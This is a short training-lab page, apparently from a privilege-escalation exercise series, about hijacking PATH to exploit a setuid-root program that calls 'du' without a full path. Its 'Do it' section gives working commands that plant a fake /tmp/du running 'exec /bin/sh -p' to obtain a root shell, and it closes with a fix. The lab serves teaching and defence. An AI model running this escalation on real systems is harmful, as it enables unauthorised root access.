# C04 · Station A — setuid calls du · ★★☆☆

> [[Chapter-04-Overview]] · Next: [[C04-Station-B-Cron-PATH]]
> Play this on `target-suid`. Full page: [[C01-Station-C-PATH-Hijack]]

`logstats` is setuid root and calls `du` with no folder. Your `du` runs as root.

## Spot it

```bash
ls -l /usr/local/bin/logstats
strings /usr/local/bin/logstats | grep du
```

## Do it

```bash
echo '#!/bin/sh' > /tmp/du
echo 'exec /bin/sh -p' >> /tmp/du
chmod +x /tmp/du
PATH=/tmp:$PATH /usr/local/bin/logstats
```

## Why

The shell searches `PATH` left to right. `/tmp` is first, so `/tmp/du` is the program. The setuid bit makes that program root. `-p` keeps the root uid.

## Fix

Call `/usr/bin/du` inside `logstats`.
